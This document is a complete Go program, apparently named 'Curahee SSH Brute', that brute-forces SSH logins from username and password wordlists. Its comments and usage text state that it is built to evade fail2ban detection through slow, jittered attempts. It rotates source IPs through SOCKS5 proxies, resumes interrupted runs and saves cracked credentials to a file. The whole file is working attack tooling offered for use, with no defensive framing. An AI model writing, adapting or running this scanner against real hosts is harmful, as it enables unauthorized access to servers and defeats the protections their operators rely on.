// Curahee SSH Brute — low-and-slow scanner that evades fail2ban.
//
// fail2ban typically bans after 5 failed attempts in 10 minutes.
// We stay under the radar:
//   - 1 attempt every N seconds (default 30s = 2/min, well under threshold)
//   - Random jitter between attempts
//   - Optional SOCKS5 proxy to rotate source IP
//   - Resumes from where it left off (saves progress to file)
//   - Can distribute across multiple proxy IPs
//
// Usage: sshbrute -host 1.2.3.4 -port 22 -users users.txt -passwords rockyou.txt [-delay 30] [-proxy socks5://host:port]

package main

import (
	"bufio"
	"encoding/json"
	"flag"
	"fmt"
	"math/rand"
	"net"
	"os"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

type Result struct {
	Host     string `json:"host"`
	Port     int    `json:"port"`
	Username string `json:"username"`
	Password string `json:"password"`
	Success  bool   `json:"success"`
	Time     string `json:"time"`
}

type Progress struct {
	UserIndex int `json:"user_index"`
	PassIndex int `json:"pass_index"`
	Attempted int `json:"attempted"`
	Found     int `json:"found"`
}

func loadLines(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	var lines []string
	scanner := bufio.NewScanner(f)
	scanner.Buffer(make([]byte, 1024*1024), 1024*1024)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" {
			lines = append(lines, line)
		}
	}
	return lines, scanner.Err()
}

func trySSH(host string, port int, user, pass string, timeout time.Duration, proxyHost string) (bool, string) {
	config := &ssh.ClientConfig{
		User: user,
		Auth: []ssh.AuthMethod{
			ssh.Password(pass),
		},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         timeout,
	}

	addr := fmt.Sprintf("%s:%d", host, port)

	var conn net.Conn
	var err error

	if proxyHost != "" {
		// Connect through SOCKS5 proxy
		conn, err = socks5Connect(proxyHost, addr, timeout)
		if err != nil {
			return false, fmt.Sprintf("proxy error: %v", err)
		}
	} else {
		conn, err = net.DialTimeout("tcp", addr, timeout)
		if err != nil {
			return false, fmt.Sprintf("connect error: %v", err)
		}
	}

	// SSH handshake over the connection
	sshConn, chans, reqs, err := ssh.NewClientConn(conn, addr, config)
	if err != nil {
		conn.Close()
		if strings.Contains(err.Error(), "unable to authenticate") ||
			strings.Contains(err.Error(), "handshake failed") {
			return false, "auth failed"
		}
		return false, err.Error()
	}

	client := ssh.NewClient(sshConn, chans, reqs)
	client.Close()
	return true, "SUCCESS"
}

func socks5Connect(proxyHost, target string, timeout time.Duration) (net.Conn, error) {
	conn, err := net.DialTimeout("tcp", proxyHost, timeout)
	if err != nil {
		return nil, err
	}

	conn.SetDeadline(time.Now().Add(timeout))

	// SOCKS5 handshake
	conn.Write([]byte{0x05, 0x01, 0x00})
	buf := make([]byte, 2)
	if _, err := conn.Read(buf); err != nil {
		conn.Close()
		return nil, err
	}

	host, portStr, _ := net.SplitHostPort(target)
	portNum := 0
	fmt.Sscanf(portStr, "%d", &portNum)

	req := []byte{0x05, 0x01, 0x00, 0x03, byte(len(host))}
	req = append(req, []byte(host)...)
	req = append(req, byte(portNum>>8), byte(portNum&0xff))
	conn.Write(req)

	resp := make([]byte, 10)
	if _, err := conn.Read(resp); err != nil {
		conn.Close()
		return nil, err
	}
	if resp[1] != 0x00 {
		conn.Close()
		return nil, fmt.Errorf("socks5 rejected: %d", resp[1])
	}

	conn.SetDeadline(time.Time{})
	return conn, nil
}

func main() {
	host := flag.String("host", "", "Target SSH host")
	port := flag.Int("port", 22, "Target SSH port")
	usersFile := flag.String("users", "", "Username wordlist file")
	passFile := flag.String("passwords", "", "Password wordlist file")
	delay := flag.Int("delay", 30, "Seconds between attempts (default 30 = evades fail2ban)")
	jitter := flag.Int("jitter", 10, "Random jitter +/- seconds added to delay")
	timeout := flag.Duration("timeout", 10*time.Second, "SSH connection timeout")
	proxy := flag.String("proxy", "", "SOCKS5 proxy (e.g. socks5://127.0.0.1:1080)")
	maxAttempts := flag.Int("max", 0, "Max attempts (0 = unlimited)")
	outputFile := flag.String("output", "ssh_results.json", "Output file for results")
	resumeFile := flag.String("resume", "", "Resume from progress file")
	flag.Parse()

	if *host == "" || *usersFile == "" || *passFile == "" {
		fmt.Fprintf(os.Stderr, "Usage: sshbrute -host <ip> -users <file> -passwords <file> [-port 22] [-delay 30] [-jitter 10] [-proxy socks5://host:port]\n")
		fmt.Fprintf(os.Stderr, "\nDesigned to evade fail2ban by spacing attempts.\n")
		fmt.Fprintf(os.Stderr, "Default: 1 attempt every 30s (+/- 10s jitter) = ~2/min\n")
		fmt.Fprintf(os.Stderr, "fail2ban default threshold: 5 failures in 10min = 0.5/min\n")
		fmt.Fprintf(os.Stderr, "\nRecommended: -delay 120 -jitter 30 for maximum stealth\n")
		os.Exit(1)
	}

	users, err := loadLines(*usersFile)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error loading users: %v\n", err)
		os.Exit(1)
	}

	passwords, err := loadLines(*passFile)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error loading passwords: %v\n", err)
		os.Exit(1)
	}

	// Parse proxy
	proxyHost := ""
	if *proxy != "" {
		proxyHost = *proxy
		for _, prefix := range []string{"socks5h://", "socks5://", "socks://", "tcp://"} {
			if strings.HasPrefix(proxyHost, prefix) {
				proxyHost = proxyHost[len(prefix):]
				break
			}
		}
	}

	total := len(users) * len(passwords)
	fmt.Printf("[sshbrute] Target: %s:%d\n", *host, *port)
	fmt.Printf("[sshbrute] Users: %d, Passwords: %d, Total: %d combinations\n", len(users), len(passwords), total)
	fmt.Printf("[sshbrute] Delay: %ds (+/-%ds jitter)\n", *delay, *jitter)
	if proxyHost != "" {
		fmt.Printf("[sshbrute] Proxy: %s\n", proxyHost)
	}
	eta := time.Duration(total*(*delay)) * time.Second
	fmt.Printf("[sshbrute] Estimated time: %s\n", eta.Round(time.Minute))
	fmt.Printf("[sshbrute] Starting...\n\n")

	// Resume support
	startUser, startPass := 0, 0
	attempted := 0
	if *resumeFile != "" {
		data, err := os.ReadFile(*resumeFile)
		if err == nil {
			var prog Progress
			if json.Unmarshal(data, &prog) == nil {
				startUser = prog.UserIndex
				startPass = prog.PassIndex
				attempted = prog.Attempted
				fmt.Printf("[sshbrute] Resuming from user %d, pass %d (%d already attempted)\n", startUser, startPass, attempted)
			}
		}
	}

	var results []Result
	found := 0

	for ui := startUser; ui < len(users); ui++ {
		passStart := 0
		if ui == startUser {
			passStart = startPass
		}
		for pi := passStart; pi < len(passwords); pi++ {
			if *maxAttempts > 0 && attempted >= *maxAttempts {
				fmt.Printf("\n[sshbrute] Max attempts (%d) reached. Stopping.\n", *maxAttempts)
				goto done
			}

			user := users[ui]
			pass := passwords[pi]
			attempted++

			success, msg := trySSH(*host, *port, user, pass, *timeout, proxyHost)

			result := Result{
				Host:     *host,
				Port:     *port,
				Username: user,
				Password: pass,
				Success:  success,
				Time:     time.Now().Format(time.RFC3339),
			}

			if success {
				found++
				fmt.Printf("[HIT] %s:%s — %s\n", user, pass, msg)
				results = append(results, result)

				// Save immediately on success
				data, _ := json.MarshalIndent(results, "", "  ")
				os.WriteFile(*outputFile, data, 0644)
			} else {
				fmt.Printf("[%d/%d] %s:%s — %s\n", attempted, total, user, pass, msg)
			}

			// Save progress for resume
			prog := Progress{UserIndex: ui, PassIndex: pi + 1, Attempted: attempted, Found: found}
			progData, _ := json.Marshal(prog)
			os.WriteFile(*outputFile+".progress", progData, 0644)

			// Delay with jitter (skip on last attempt)
			if ui < len(users)-1 || pi < len(passwords)-1 {
				actualDelay := *delay
				if *jitter > 0 {
					actualDelay += rand.Intn(*jitter*2) - *jitter
					if actualDelay < 1 {
						actualDelay = 1
					}
				}
				time.Sleep(time.Duration(actualDelay) * time.Second)
			}
		}
	}

done:
	// Save final results
	if len(results) > 0 {
		data, _ := json.MarshalIndent(results, "", "  ")
		os.WriteFile(*outputFile, data, 0644)
	}

	fmt.Printf("\n[sshbrute] Complete: %d attempted, %d found\n", attempted, found)
	if found > 0 {
		fmt.Printf("[sshbrute] Results saved to %s\n", *outputFile)
		for _, r := range results {
			fmt.Printf("  [CRACKED] %s:%s@%s:%d\n", r.Username, r.Password, r.Host, r.Port)
		}
	}
}
